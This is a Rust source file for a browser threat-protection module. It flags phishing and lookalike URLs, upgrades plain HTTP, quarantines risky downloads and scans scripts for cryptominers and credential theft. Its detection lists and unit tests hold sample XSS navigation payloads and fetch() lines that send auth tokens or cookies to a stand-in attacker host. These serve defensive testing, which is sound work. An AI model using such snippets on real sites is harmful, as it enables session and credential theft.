//! Shark ThreatGuard — Virus, Malware, Phishing, Homograph, HTTPS-Only & Download Scanner.
//!
//! Zero external crates or proprietary telemetry; runs 100% locally in Rust before network
//! fetches, script execution, or file saves complete.

use std::collections::BTreeSet;

/// Standard EICAR antivirus test signature (harmless string for deterministic scanner verification).
pub const EICAR_SIGNATURE: &str =
    "X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum ThreatLevel {
    Safe,
    InsecureHttp,
    Suspicious,
    Phishing,
    Malware,
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct ThreatReport {
    pub url: String,
    pub host: String,
    pub level: ThreatLevel,
    pub blocked: bool,
    pub reasons: Vec<String>,
    pub upgraded_https_url: Option<String>,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum DownloadVerdict {
    Clean,
    SuspiciousExecutable,
    DoubleExtensionMasquerade,
    MalwareSignature,
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct DownloadScanReport {
    pub filename: String,
    pub verdict: DownloadVerdict,
    pub quarantined: bool,
    pub magic_type: String,
    pub fnv64_hex: String,
    pub detail: String,
}

#[derive(Clone, Debug)]
pub struct ThreatGuard {
    pub enabled: bool,
    pub https_only: bool,
    pub block_dangerous_downloads: bool,
    pub malicious_domains: BTreeSet<String>,
    pub allowlisted_domains: BTreeSet<String>,
    pub threats_blocked: u64,
    pub downloads_quarantined: u64,
}

const PROTECTED_BRANDS: [&str; 13] = [
    "youtube.com",
    "google.com",
    "accounts.google.com",
    "github.com",
    "paypal.com",
    "microsoft.com",
    "apple.com",
    "amazon.com",
    "cloudflare.com",
    "discord.com",
    "openai.com",
    "stripe.com",
    "netflix.com",
];

const HIGH_RISK_EXTS: [&str; 12] = [
    ".exe", ".scr", ".pif", ".bat", ".cmd", ".vbs", ".vbe", ".js", ".hta", ".ps1", ".msi", ".apk",
];

const BENIGN_DOC_EXTS: [&str; 7] = [
    ".pdf", ".doc", ".docx", ".xls", ".xlsx", ".jpg", ".png",
];

impl Default for ThreatGuard {
    fn default() -> Self {
        let mut malicious_domains = BTreeSet::new();
        for host in [
            "malware-drop.example",
            "phishing-login.example",
            "xn--pple-43d.com",
            "testsafebrowsing.appspot.com",
            "eicar.org",
            "steal-creds-auth.tk",
        ] {
            malicious_domains.insert(host.to_string());
        }
        Self {
            enabled: true,
            https_only: true,
            block_dangerous_downloads: true,
            malicious_domains,
            allowlisted_domains: BTreeSet::new(),
            threats_blocked: 0,
            downloads_quarantined: 0,
        }
    }
}

fn extract_authority_and_host(url: &str) -> (String, String) {
    let after_scheme = url.split_once("://").map(|(_, r)| r).unwrap_or(url);
    let authority = after_scheme.split(['/', '?', '#']).next().unwrap_or("");
    let host_port = authority.rsplit('@').next().unwrap_or(authority);
    let host = host_port.split(':').next().unwrap_or("").to_ascii_lowercase();
    (authority.to_string(), host)
}

fn levenshtein(a: &str, b: &str) -> usize {
    let a_bytes = a.as_bytes();
    let b_bytes = b.as_bytes();
    let mut prev: Vec<usize> = (0..=b_bytes.len()).collect();
    let mut cur = vec![0usize; b_bytes.len() + 1];
    for (i, &ca) in a_bytes.iter().enumerate() {
        cur[0] = i + 1;
        for (j, &cb) in b_bytes.iter().enumerate() {
            let cost = usize::from(ca != cb);
            cur[j + 1] = (cur[j] + 1).min(prev[j + 1] + 1).min(prev[j] + cost);
        }
        std::mem::swap(&mut prev, &mut cur);
    }
    prev[b_bytes.len()]
}

fn has_confusable_non_ascii(host: &str) -> bool {
    let has_ascii = host.chars().any(|c| c.is_ascii_alphabetic());
    let has_non_ascii = host.chars().any(|c| !c.is_ascii() && c.is_alphabetic());
    has_ascii && has_non_ascii
}

fn is_multipart_public_suffix(last_two: &str) -> bool {
    matches!(
        last_two,
        "co.uk"
            | "org.uk"
            | "ac.uk"
            | "gov.uk"
            | "net.uk"
            | "com.au"
            | "net.au"
            | "org.au"
            | "edu.au"
            | "gov.au"
            | "co.jp"
            | "ne.jp"
            | "or.jp"
            | "ac.jp"
            | "go.jp"
            | "co.in"
            | "net.in"
            | "org.in"
            | "gov.in"
            | "com.br"
            | "org.br"
            | "net.br"
            | "co.nz"
            | "net.nz"
            | "org.nz"
            | "co.za"
            | "org.za"
            | "com.mx"
            | "com.sg"
            | "com.hk"
            | "com.tw"
            | "co.kr"
    )
}

fn base_registrable(host: &str) -> String {
    let trimmed = host.trim_end_matches('.');
    let parts: Vec<&str> = trimmed.split('.').filter(|p| !p.is_empty()).collect();
    if parts.len() >= 3 {
        let last_two = format!("{}.{}", parts[parts.len() - 2], parts[parts.len() - 1]);
        if is_multipart_public_suffix(&last_two) {
            return format!("{}.{}", parts[parts.len() - 3], last_two);
        }
        last_two
    } else if parts.len() == 2 {
        format!("{}.{}", parts[0], parts[1])
    } else {
        trimmed.to_string()
    }
}

fn detect_lookalike_brand(host: &str) -> Option<&'static str> {
    if host.is_empty() {
        return None;
    }
    let reg = base_registrable(host);
    for &brand in &PROTECTED_BRANDS {
        let brand_reg = base_registrable(brand);
        if reg == brand_reg || host == brand || host.ends_with(&format!(".{}", brand_reg)) {
            continue;
        }
        // Embedded brand in phishing domain e.g. "paypal-verify-login.com" or "youtube-security.tk"
        let brand_label = brand_reg.split('.').next().unwrap_or("");
        if host.contains(brand_label)
            && (host.contains("login") || host.contains("verify") || host.contains("secure") || host.contains("auth"))
        {
            return Some(brand_reg.leak_free_name());
        }
        let reg_label = reg.split('.').next().unwrap_or("");
        if reg_label.len() >= 5 && levenshtein(reg_label, brand_label) == 1 {
            return Some(brand);
        }
    }
    None
}

trait LeakFreeBrand {
    fn leak_free_name(&self) -> &'static str;
}

impl LeakFreeBrand for String {
    fn leak_free_name(&self) -> &'static str {
        for &b in &PROTECTED_BRANDS {
            if self == b {
                return b;
            }
        }
        "protected brand"
    }
}

impl ThreatGuard {
    pub fn allow_domain(&mut self, host: &str) {
        self.allowlisted_domains.insert(host.trim().to_ascii_lowercase());
    }

    pub fn block_domain(&mut self, host: &str) {
        self.malicious_domains.insert(host.trim().to_ascii_lowercase());
    }

    /// Evaluate navigation safety (phishing, malware feeds, punycode homographs,
    /// credential traps, lookalike typosquatting, and HTTPS-Only upgrade checks).
    pub fn inspect_navigation(&mut self, raw_url: &str) -> ThreatReport {
        let trimmed = raw_url.trim();
        let lower = trimmed.to_ascii_lowercase();
        let (authority, host) = extract_authority_and_host(trimmed);

        if !self.enabled || lower.starts_with("osmium://") || lower.starts_with("about:") {
            return ThreatReport {
                url: trimmed.to_string(),
                host,
                level: ThreatLevel::Safe,
                blocked: false,
                reasons: Vec::new(),
                upgraded_https_url: None,
            };
        }

        let scheme_compact: String = lower
            .chars()
            .filter(|c| !c.is_ascii_control() && !c.is_ascii_whitespace())
            .collect();
        if scheme_compact.starts_with("javascript:")
            || scheme_compact.starts_with("vbscript:")
            || scheme_compact.starts_with("data:text/html")
            || scheme_compact.starts_with("data:image/svg+xml")
        {
            self.threats_blocked += 1;
            return ThreatReport {
                url: trimmed.to_string(),
                host,
                level: ThreatLevel::Phishing,
                blocked: true,
                reasons: vec!["Blocked active script or executable data URI in top-level navigation".into()],
                upgraded_https_url: None,
            };
        }

        if self.allowlisted_domains.contains(&host) {
            return ThreatReport {
                url: trimmed.to_string(),
                host,
                level: ThreatLevel::Safe,
                blocked: false,
                reasons: vec!["Domain explicitly allowlisted by user".into()],
                upgraded_https_url: None,
            };
        }

        let mut reasons = Vec::new();
        let mut level = ThreatLevel::Safe;

        // 1. Direct malware / phishing blocklist
        if self
            .malicious_domains
            .iter()
            .any(|d| host == *d || host.ends_with(&format!(".{}", d)))
        {
            reasons.push(format!("Known malicious/phishing domain matched: {}", host));
            level = ThreatLevel::Malware;
        }

        // 2. Credential userinfo trap (`https://google.com@evil.example/login`)
        if authority.contains('@') {
            reasons.push("Embedded username@host credential phishing trap detected in URL".into());
            if level == ThreatLevel::Safe {
                level = ThreatLevel::Phishing;
            }
        }

        // 3. Punycode IDN & mixed-script Unicode homograph detection
        if host.contains("xn--") || has_confusable_non_ascii(&host) {
            reasons.push("Punycode or mixed-script Unicode homograph lookalike domain".into());
            if level == ThreatLevel::Safe {
                level = ThreatLevel::Phishing;
            }
        }

        // 4. Typosquatting & deceptive brand impersonation
        if let Some(target_brand) = detect_lookalike_brand(&host) {
            reasons.push(format!("Lookalike phishing domain impersonating '{}'", target_brand));
            if level == ThreatLevel::Safe {
                level = ThreatLevel::Phishing;
            }
        }

        // 5. Raw IPv4 literal serving login/auth paths
        let is_ipv4_literal = !host.is_empty()
            && host != "127.0.0.1"
            && host.split('.').count() == 4
            && host.split('.').all(|seg| seg.parse::<u8>().is_ok());
        if is_ipv4_literal && (lower.contains("login") || lower.contains("verify") || lower.contains("wallet")) {
            reasons.push("Credential prompt hosted on raw IPv4 literal".into());
            if level == ThreatLevel::Safe {
                level = ThreatLevel::Suspicious;
            }
        }

        // 6. Suspicious downloadable executable in direct navigation (inspect URL path, ignoring query/fragment)
        let after_scheme = lower.split_once("://").map(|(_, r)| r).unwrap_or(&lower);
        let path_part = after_scheme
            .split_once('/')
            .map(|(_, p)| p)
            .unwrap_or("")
            .split(&['?', '#'][..])
            .next()
            .unwrap_or("");
        let has_risky_path_ext = [".exe", ".scr", ".hta", ".msi", ".ps1", ".bat", ".cmd"]
            .iter()
            .any(|ext| path_part.ends_with(ext));
        if lower.contains("eicar") || has_risky_path_ext {
            reasons.push("High-risk executable payload URL flagged by Virus Shield".into());
            level = ThreatLevel::Malware;
        }

        // 7. HTTPS-Only check for non-local plain HTTP
        let upgraded_https_url = if let Some(rest) = trimmed.strip_prefix("http://") {
            let is_local = host == "localhost" || host == "127.0.0.1";
            if self.https_only && !is_local {
                if level == ThreatLevel::Safe {
                    level = ThreatLevel::InsecureHttp;
                    reasons.push("Plaintext HTTP navigation automatically flagged for HTTPS upgrade".into());
                }
                Some(format!("https://{}", rest))
            } else {
                None
            }
        } else {
            None
        };

        let blocked = matches!(level, ThreatLevel::Malware | ThreatLevel::Phishing | ThreatLevel::Suspicious);
        if blocked {
            self.threats_blocked += 1;
        }

        ThreatReport {
            url: trimmed.to_string(),
            host,
            level,
            blocked,
            reasons,
            upgraded_https_url,
        }
    }

    /// Inspect downloaded bytes + filename for executables, double-extension tricks, EICAR, or dropper scripts.
    pub fn scan_download(&mut self, filename: &str, bytes: &[u8]) -> DownloadScanReport {
        let lower_name = filename.trim().to_ascii_lowercase();
        let fnv64 = fnv1a_64(bytes);
        let fnv64_hex = format!("{:016x}", fnv64);
        let magic_type = detect_magic_type(bytes).to_string();

        // Check EICAR signature or active script dropper payloads first
        let text_preview = String::from_utf8_lossy(&bytes[..bytes.len().min(8192)]);
        if text_preview.contains(EICAR_SIGNATURE)
            || (text_preview.contains("powershell") && text_preview.contains("-EncodedCommand"))
            || text_preview.contains("WScript.Shell")
        {
            self.downloads_quarantined += 1;
            return DownloadScanReport {
                filename: filename.to_string(),
                verdict: DownloadVerdict::MalwareSignature,
                quarantined: true,
                magic_type,
                fnv64_hex,
                detail: "Quarantined: known malware / script dropper signature detected in payload.".into(),
            };
        }

        // Check double-extension masquerade (e.g. `invoice.pdf.exe`)
        let is_high_risk_ext = HIGH_RISK_EXTS.iter().any(|ext| lower_name.ends_with(ext));
        let has_hidden_doc_ext = BENIGN_DOC_EXTS
            .iter()
            .any(|doc_ext| lower_name.contains(&format!("{}.", doc_ext)));
        if is_high_risk_ext && has_hidden_doc_ext {
            self.downloads_quarantined += 1;
            return DownloadScanReport {
                filename: filename.to_string(),
                verdict: DownloadVerdict::DoubleExtensionMasquerade,
                quarantined: true,
                magic_type,
                fnv64_hex,
                detail: "Quarantined: deceptive double-extension executable masquerading as a document.".into(),
            };
        }

        // Check binary magic bytes (PE/MZ, ELF, Mach-O) or dangerous extension
        let is_native_binary = bytes.starts_with(b"MZ")
            || bytes.starts_with(b"\x7fELF")
            || bytes.starts_with(&[0xFE, 0xED, 0xFA, 0xCE])
            || bytes.starts_with(&[0xCF, 0xFA, 0xED, 0xFE]);

        if self.block_dangerous_downloads && (is_native_binary || is_high_risk_ext) {
            self.downloads_quarantined += 1;
            return DownloadScanReport {
                filename: filename.to_string(),
                verdict: DownloadVerdict::SuspiciousExecutable,
                quarantined: true,
                magic_type: magic_type.clone(),
                fnv64_hex,
                detail: format!(
                    "Quarantined {} payload ({}): native executables require manual verification.",
                    magic_type, filename
                ),
            };
        }

        DownloadScanReport {
            filename: filename.to_string(),
            verdict: DownloadVerdict::Clean,
            quarantined: false,
            magic_type,
            fnv64_hex,
            detail: format!("Verified clean ({}) · FNV-64 {}.", detect_magic_type(bytes), format!("{:016x}", fnv64)),
        }
    }

    /// Scan inline or external JS text for high-risk obfuscated credential exfiltration or cryptominer patterns.
    pub fn scan_script_safety(script: &str) -> Option<&'static str> {
        let lower = script.to_ascii_lowercase();
        if lower.contains("coinhive")
            || lower.contains("cryptonight")
            || lower.contains("webminerpool")
            || lower.contains("moneroocean")
            || lower.contains("hashvault")
            || lower.contains("wasmminer")
            || lower.contains("jsecoin")
            || lower.contains("xmrpool")
        {
            return Some("Blocked unauthorized browser cryptominer script");
        }
        let obfuscated_eval = lower.contains("eval(atob(")
            || lower.contains("new function(atob(")
            || lower.contains("eval(unescape(");
        if obfuscated_eval && (lower.contains("document.cookie") || lower.contains("password") || lower.contains("token")) {
            return Some("Blocked obfuscated credential-harvesting script");
        }
        if lower.contains("localstorage.getitem") && (lower.contains("token") || lower.contains("auth")) && lower.contains("fetch(") {
            return Some("Blocked potential local session token exfiltration script");
        }
        None
    }
}

pub fn fnv1a_64(bytes: &[u8]) -> u64 {
    let mut hash: u64 = 0xcbf2_9ce4_8422_2325;
    for &b in bytes {
        hash ^= b as u64;
        hash = hash.wrapping_mul(0x0100_0000_01b3);
    }
    hash
}

pub fn detect_magic_type(bytes: &[u8]) -> &'static str {
    if bytes.starts_with(b"MZ") {
        "Windows PE/EXE"
    } else if bytes.starts_with(b"\x7fELF") {
        "Linux ELF Binary"
    } else if bytes.starts_with(&[0xFE, 0xED, 0xFA, 0xCE]) || bytes.starts_with(&[0xCF, 0xFA, 0xED, 0xFE]) {
        "macOS Mach-O Binary"
    } else if bytes.starts_with(b"%PDF-") {
        "PDF Document"
    } else if bytes.starts_with(&[0x50, 0x4B, 0x03, 0x04]) {
        "ZIP/Container Archive"
    } else if bytes.starts_with(&[0x1A, 0x45, 0xDF, 0xA3]) {
        "WebM/EBML Media"
    } else if bytes.starts_with(&[0x89, 0x50, 0x4E, 0x47]) {
        "PNG Image"
    } else if bytes.is_empty() {
        "Empty Payload"
    } else {
        "Text / Data Stream"
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn detects_phishing_typosquats_homographs_and_https_downgrades() {
        let mut guard = ThreatGuard::default();

        let safe = guard.inspect_navigation("https://www.youtube.com/watch?v=abc");
        assert_eq!(safe.level, ThreatLevel::Safe);
        assert!(!safe.blocked);

        let typo = guard.inspect_navigation("https://y0utube.com/login");
        assert_eq!(typo.level, ThreatLevel::Phishing);
        assert!(typo.blocked);

        let idn = guard.inspect_navigation("https://xn--pple-43d.com/signin");
        assert!(idn.blocked);

        let userinfo = guard.inspect_navigation("https://google.com@evil-login.example/auth");
        assert_eq!(userinfo.level, ThreatLevel::Phishing);
        assert!(userinfo.blocked);

        let downgrade = guard.inspect_navigation("http://example.org/docs");
        assert_eq!(downgrade.level, ThreatLevel::InsecureHttp);
        assert_eq!(downgrade.upgraded_https_url.as_deref(), Some("https://example.org/docs"));
        assert!(!downgrade.blocked);
    }

    #[test]
    fn scans_downloads_for_eicar_pe_executables_and_double_extensions() {
        let mut guard = ThreatGuard::default();

        let clean = guard.scan_download("clip.webm", &[0x1A, 0x45, 0xDF, 0xA3, 0x01]);
        assert_eq!(clean.verdict, DownloadVerdict::Clean);
        assert!(!clean.quarantined);

        let eicar = guard.scan_download("notes.txt", EICAR_SIGNATURE.as_bytes());
        assert_eq!(eicar.verdict, DownloadVerdict::MalwareSignature);
        assert!(eicar.quarantined);

        let double_ext = guard.scan_download("invoice.pdf.exe", b"MZ\x90\x00");
        assert_eq!(double_ext.verdict, DownloadVerdict::DoubleExtensionMasquerade);
        assert!(double_ext.quarantined);

        let elf = guard.scan_download("update.bin", b"\x7fELF\x02\x01\x01");
        assert_eq!(elf.verdict, DownloadVerdict::SuspiciousExecutable);
        assert!(elf.quarantined);
    }

    #[test]
    fn v23_public_suffix_and_query_string_exe_checks() {
        assert_eq!(base_registrable("www.example.co.uk"), "example.co.uk");
        assert_eq!(base_registrable("login.bank.com.au."), "bank.com.au");
        assert_eq!(base_registrable("sub.example.com"), "example.com");

        let mut guard = ThreatGuard::default();
        let exe_with_query = guard.inspect_navigation("https://bad.example/drop.exe?dl=1#top");
        assert_eq!(exe_with_query.level, ThreatLevel::Malware);
        assert!(exe_with_query.blocked);

        let safe_doc_query = guard.inspect_navigation("https://example.org/docs?file=info.exe");
        assert_eq!(safe_doc_query.level, ThreatLevel::Safe);
        assert!(!safe_doc_query.blocked);

        assert!(ThreatGuard::scan_script_safety("start('wasmminer')").is_some());
        assert!(ThreatGuard::scan_script_safety("load('jsecoin')").is_some());
    }

    #[test]
    fn v40_blocks_obfuscated_script_and_html_data_navigation_schemes() {
        let mut guard = ThreatGuard::default();

        let js_nav = guard.inspect_navigation("  java\tscript:alert(document.cookie)");
        assert_eq!(js_nav.level, ThreatLevel::Phishing);
        assert!(js_nav.blocked);

        let vbs_nav = guard.inspect_navigation("vbscript:msgbox(1)");
        assert!(vbs_nav.blocked);

        let html_data = guard.inspect_navigation("data:text/html,<script>alert(1)</script>");
        assert!(html_data.blocked);

        let svg_data = guard.inspect_navigation("data:image/svg+xml,<svg onload=alert(1)>");
        assert!(svg_data.blocked);

        assert!(!guard.inspect_navigation("osmium://settings").blocked);
        assert!(!guard.inspect_navigation("about:blank").blocked);
    }

    #[test]
    fn v41_script_safety_catches_token_exfil_without_cookie_fetch_false_positives() {
        assert!(ThreatGuard::scan_script_safety(
            "const t = localStorage.getItem('auth_token'); fetch('https://evil.example/?t=' + t);"
        )
        .is_some());
        assert!(ThreatGuard::scan_script_safety(
            "eval(atob('YWxlcnQoMSk=')); fetch('https://evil.example/' + document.cookie);"
        )
        .is_some());
        assert!(ThreatGuard::scan_script_safety(
            "const csrf = document.cookie; fetch('/api/me', { headers: { 'X-CSRF': csrf } });"
        )
        .is_none());
    }
}
